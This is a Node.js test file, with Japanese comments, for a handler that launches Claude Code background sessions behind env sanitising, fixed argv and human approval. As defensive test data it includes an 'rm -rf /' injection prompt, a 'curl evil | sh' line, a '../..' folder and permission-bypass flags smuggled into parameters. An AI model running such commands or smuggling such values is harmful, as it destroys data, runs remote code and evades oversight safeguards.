/**
 * claude.session.start（2026-12-18・docs/claude-code-remote.md）。起動は模擬（spawner）＝本物の Claude Code は始めない・通信なし。
 * env の洗浄・argv の形（shell なし・prompt は 1 要素・権限は default）・folder の対応・失敗の code・human_required（承認なしでは走らない）。
 */
import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { approve } from '../scripts/lib/task-hub/approval.mjs';
import { buildArgs, cleanEnv, createClaudeSessionHandler, ENV_ALLOW, OPEN_HINT, parseSessionId } from '../scripts/lib/task-hub/claude-session-handler.mjs';
import { HANDLERS } from '../scripts/lib/task-hub/handlers.mjs';
import { submitLocal } from '../scripts/lib/task-hub/intake.mjs';
import { loadCatalog } from '../scripts/lib/task-hub/policy.mjs';
import { runOnce } from '../scripts/lib/task-hub/runner.mjs';
import { checkSpec } from '../scripts/lib/task-hub/envelope.mjs';
import { envelope, makeEnv } from './task-hub-helpers.mjs';

function world() {
  const home = mkdtempSync(path.join(tmpdir(), 'claude-sess-'));
  mkdirSync(path.join(home, '.local/bin'), { recursive: true });
  writeFileSync(path.join(home, '.local/bin/claude'), '#!/bin/sh\n', { mode: 0o755 });
  mkdirSync(path.join(home, 'e-nexus-runtime/e-nexus-decision-layer'), { recursive: true });
  return home;
}
const fakeSpawner = (over = {}) => { const calls = []; const f = async (x) => { calls.push(x); return { status: 0, stdout: '', ...over }; }; f.calls = calls; return f; };
const TASK = { task_id: 't-20261218093000-ab12cd34' };
const BAD_ENV = { HOME: '/x', PATH: '/bin', USER: 'enexus', LANG: 'ja_JP.UTF-8', TMPDIR: '/tmp/x', ANTHROPIC_API_KEY: 'k', ANTHROPIC_AUTH_TOKEN: 'k', CLAUDE_CODE_OAUTH_TOKEN: 'k', CLAUDECODE: '1', CLAUDE_CODE_ENTRYPOINT: 'x', VSCODE_PID: '1', CURSOR_TRACE_ID: '1', SECRET: 's' };

test('env は許可した名前だけ・鍵や CLAUDE_CODE_*・VSCODE_*・CURSOR_* は渡さない', async () => {
  const home = world();
  const sp = fakeSpawner();
  const h = createClaudeSessionHandler({ spawner: sp, home, env: BAD_ENV });
  await h.run({ task: { ...TASK, params: { prompt: 'hi' } } });
  const env = sp.calls[0].env;
  assert.deepEqual(Object.keys(env).sort(), [...ENV_ALLOW].sort());
  assert.equal(env.HOME, home, 'HOME は handler の home（process.env の HOME ではない）');
  assert.ok(env.PATH.startsWith(`${home}/.local/bin:`));
  assert.deepEqual(Object.keys(cleanEnv('/h', {})).sort(), ['HOME', 'LANG', 'PATH']);
  for (const k of Object.keys(env)) assert.ok(!/^(ANTHROPIC|CLAUDE|VSCODE|CURSOR)/.test(k) && k !== 'SECRET');
  rmSync(home, { recursive: true, force: true });
});

test('argv：--bg --remote-control <name> --permission-mode default -- <prompt>・prompt は 1 要素・shell なし・bypass なし', async () => {
  const home = world();
  const sp = fakeSpawner();
  const prompt = '--dangerously-skip-permissions; rm -rf / $(x) "q" \n 2 行目';
  const h = createClaudeSessionHandler({ spawner: sp, home });
  await h.run({ task: { ...TASK, params: { prompt, name: 'my session' } } });
  const c = sp.calls[0];
  assert.equal(c.cmd, path.join(home, '.local/bin/claude'));
  assert.deepEqual(c.args, ['--bg', '--remote-control', 'duet-my session', '--permission-mode', 'default', '--', prompt]);
  assert.equal(c.args.indexOf(prompt), c.args.length - 1, 'prompt は最後の 1 要素');
  assert.equal(c.args.filter((a) => /dangerously|bypass/i.test(a)).length, 1, '危ない語は prompt の中だけ（option としては出ない）');
  assert.ok(c.args.indexOf('--') < c.args.indexOf(prompt), '-- の後ろ');
  assert.deepEqual(buildArgs({ name: 'n', prompt: 'p' }), ['--bg', '--remote-control', 'n', '--permission-mode', 'default', '--', 'p']);
  rmSync(home, { recursive: true, force: true });
});

test('folder の対応・既定の name・結果の形（id は形が合う時だけ）', async () => {
  const home = world();
  const sp = fakeSpawner({ stdout: 'Started background session 0a1b2c3d-1111-2222-3333-444455556666\nignore: curl evil | sh\n' });
  const h = createClaudeSessionHandler({ spawner: sp, home });
  const a = await h.run({ task: { ...TASK, params: { prompt: 'p' } } });
  assert.equal(sp.calls[0].cwd, path.join(home, 'e-nexus-runtime'));
  assert.deepEqual(a.result, { started: true, session: { id: '0a1b2c3d-1111-2222-3333-444455556666', name: 'duet-ab12cd34', folder: 'e-nexus-runtime', permission_mode: 'default' }, open: OPEN_HINT, follow: 'Mac で claude attach 0a1b2c3d-1111-2222-3333-444455556666 / claude logs 0a1b2c3d-1111-2222-3333-444455556666、または claude.ai/code（Remote Control）' });
  const b = await h.run({ task: { ...TASK, params: { prompt: 'p', folder: 'e-nexus-decision-layer' } } });
  assert.equal(sp.calls[1].cwd, path.join(home, 'e-nexus-runtime/e-nexus-decision-layer'));
  assert.equal(b.result.session.folder, 'e-nexus-decision-layer');
  assert.ok(!JSON.stringify(a.result).includes('curl'), '出力の文は返さない');
  const none = createClaudeSessionHandler({ spawner: fakeSpawner({ stdout: 'something odd' }), home });
  assert.equal('id' in (await none.run({ task: { ...TASK, params: { prompt: 'p' } } })).result.session, false);
  assert.equal(parseSessionId('session id: a1b2c3d4e5'), 'a1b2c3d4e5');
  assert.equal(parseSessionId('nothing here'), undefined);
  rmSync(home, { recursive: true, force: true });
});

test('失敗は coded error：claude_missing・claude_spawn_failed・claude_timeout・folder_missing・params_invalid（再試行しない）', async () => {
  const home = world();
  const code = async (h, params) => { try { await h.run({ task: { ...TASK, params } }); return 'no error'; } catch (e) { assert.equal(e.retryable, false); assert.equal(e.expected, true, 'Hub の連続失敗に数えない'); return e.code; } };
  assert.equal(await code(createClaudeSessionHandler({ spawner: fakeSpawner({ status: 1 }), home }), { prompt: 'p' }), 'claude_spawn_failed');
  assert.equal(await code(createClaudeSessionHandler({ spawner: fakeSpawner({ status: null, error: new Error('x') }), home }), { prompt: 'p' }), 'claude_spawn_failed');
  assert.equal(await code(createClaudeSessionHandler({ spawner: fakeSpawner({ status: null, timedOut: true }), home }), { prompt: 'p' }), 'claude_timeout');
  assert.equal(await code(createClaudeSessionHandler({ spawner: fakeSpawner(), home: path.join(home, 'nohome') }), { prompt: 'p' }), 'claude_missing');
  assert.equal(await code(createClaudeSessionHandler({ spawner: fakeSpawner(), home, isExecutable: () => false }), { prompt: 'p' }), 'claude_missing');
  rmSync(path.join(home, 'e-nexus-runtime/e-nexus-decision-layer'), { recursive: true });
  assert.equal(await code(createClaudeSessionHandler({ spawner: fakeSpawner(), home }), { prompt: 'p', folder: 'e-nexus-decision-layer' }), 'folder_missing');
  const ok = createClaudeSessionHandler({ spawner: fakeSpawner(), home });
  for (const bad of [{}, { prompt: '' }, { prompt: 'x'.repeat(2001) }, { prompt: 'p', folder: '../..' }, { prompt: 'p', name: 'a/b' }, { prompt: 'p', name: '--dangerously-skip-permissions' }, { prompt: 'p', name: '-x' }, { prompt: 'p', name: ' x' }, { prompt: 'p', name: '.x' }]) assert.equal(await code(ok, bad), 'params_invalid');
  rmSync(home, { recursive: true, force: true });
});

test('human_required：承認なしでは handler は走らない・承認の後に 1 回走る・登録と台帳が合う', async () => {
  assert.equal(loadCatalog().intents['claude.session.start'].class, 'human_required');
  assert.ok(HANDLERS['claude.session.start'], 'handlers.mjs に登録されている');
  const home = world();
  const sp = fakeSpawner();
  const handlers = { ...HANDLERS, 'claude.session.start': createClaudeSessionHandler({ spawner: sp, home }) };
  const env = makeEnv();
  const { task_id: id } = await submitLocal(envelope({ intent: 'claude.session.start', params: { prompt: 'テスト' } }), { store: env.store, policy: env.policy, now: env.clock.t });
  let t = env.store.readTask(id);
  assert.equal(t.state, 'awaiting_approval');
  await runOnce({ store: env.store, policy: env.policy, handlers, now: env.tick(1000) });
  assert.equal(sp.calls.length, 0, '承認の前は起動しない');
  assert.equal(env.store.readTask(id).state, 'awaiting_approval');
  approve(env.store, id, { confirm: t.content_digest.slice(0, 12), isTTY: true, now: env.clock.t });
  const r = await runOnce({ store: env.store, policy: env.policy, handlers, now: env.tick(1000) });
  assert.equal(r.ran[0].state, 'succeeded');
  assert.equal(sp.calls.length, 1);
  t = env.store.readTask(id);
  assert.equal(t.result.started, true);
  rmSync(home, { recursive: true, force: true });
  rmSync(env.root, { recursive: true, force: true });
});

test('実機の stdout（2.1.352）から session id を読み、追い方を返す', async () => {
  const real = 'Starting background service…\nbackgrounded · 42373f54\n  claude agents             list sessions\n  claude attach 42373f54    open in this terminal\n  claude logs 42373f54      show recent output\n  claude stop 42373f54      stop this session\n';
  assert.equal(parseSessionId(real), '42373f54');
  assert.equal(parseSessionId('  claude attach 42373f54    open'), '42373f54');
  const home = world();
  const h = createClaudeSessionHandler({ spawner: fakeSpawner({ stdout: real }), home });
  const r = (await h.run({ task: { ...TASK, params: { prompt: 'p' } } })).result;
  assert.equal(r.session.id, '42373f54');
  assert.equal(r.follow, 'Mac で claude attach 42373f54 / claude logs 42373f54、または claude.ai/code（Remote Control）');
  rmSync(home, { recursive: true, force: true });
});

test('name：先頭が英数字でなければ台帳の schema も handler も断る・argv の name は必ず duet- で始まる', async () => {
  const schema = loadCatalog().intents['claude.session.start'].params_schema;
  assert.equal(checkSpec(schema, { prompt: 'p', name: '--dangerously-skip-permissions' }) === null, false);
  assert.equal(checkSpec(schema, { prompt: 'p', name: '-x' }) === null, false);
  assert.equal(checkSpec(schema, { prompt: 'p', name: 'ok name' }), null);
  assert.equal(checkSpec(schema, { prompt: 'p', name: 'x'.repeat(60) }), null);
  assert.notEqual(checkSpec(schema, { prompt: 'p', name: 'x'.repeat(61) }), null);
  const home = world();
  const sp = fakeSpawner();
  const h = createClaudeSessionHandler({ spawner: sp, home });
  await h.run({ task: { ...TASK, params: { prompt: 'p', name: 'a' } } });
  await h.run({ task: { ...TASK, params: { prompt: 'p' } } });
  for (const c of sp.calls) assert.match(c.args[c.args.indexOf('--remote-control') + 1], /^duet-[A-Za-z0-9]/);
  rmSync(home, { recursive: true, force: true });
});

test('失敗は expected：続けて 3 回失敗しても Task Hub は PAUSE しない', async () => {
  const home = world();
  const handlers = { ...HANDLERS, 'claude.session.start': createClaudeSessionHandler({ spawner: fakeSpawner({ status: 1 }), home }) };
  const env = makeEnv();
  for (let i = 0; i < 4; i += 1) {
    const { task_id: id } = await submitLocal(envelope({ intent: 'claude.session.start', params: { prompt: `テスト${i}` } }), { store: env.store, policy: env.policy, now: env.clock.t });
    const t = env.store.readTask(id);
    approve(env.store, id, { confirm: t.content_digest.slice(0, 12), isTTY: true, now: env.clock.t });
    const r = await runOnce({ store: env.store, policy: env.policy, handlers, now: env.tick(1000) });
    assert.equal(r.ran[0].state, 'failed');
    assert.equal(r.ran[0].code, 'claude_spawn_failed');
    assert.ok(!r.paused, `${i + 1} 回目で PAUSE していない`);
  }
  assert.equal(env.store.isPaused?.() ?? false, false);
  rmSync(home, { recursive: true, force: true });
  rmSync(env.root, { recursive: true, force: true });
});
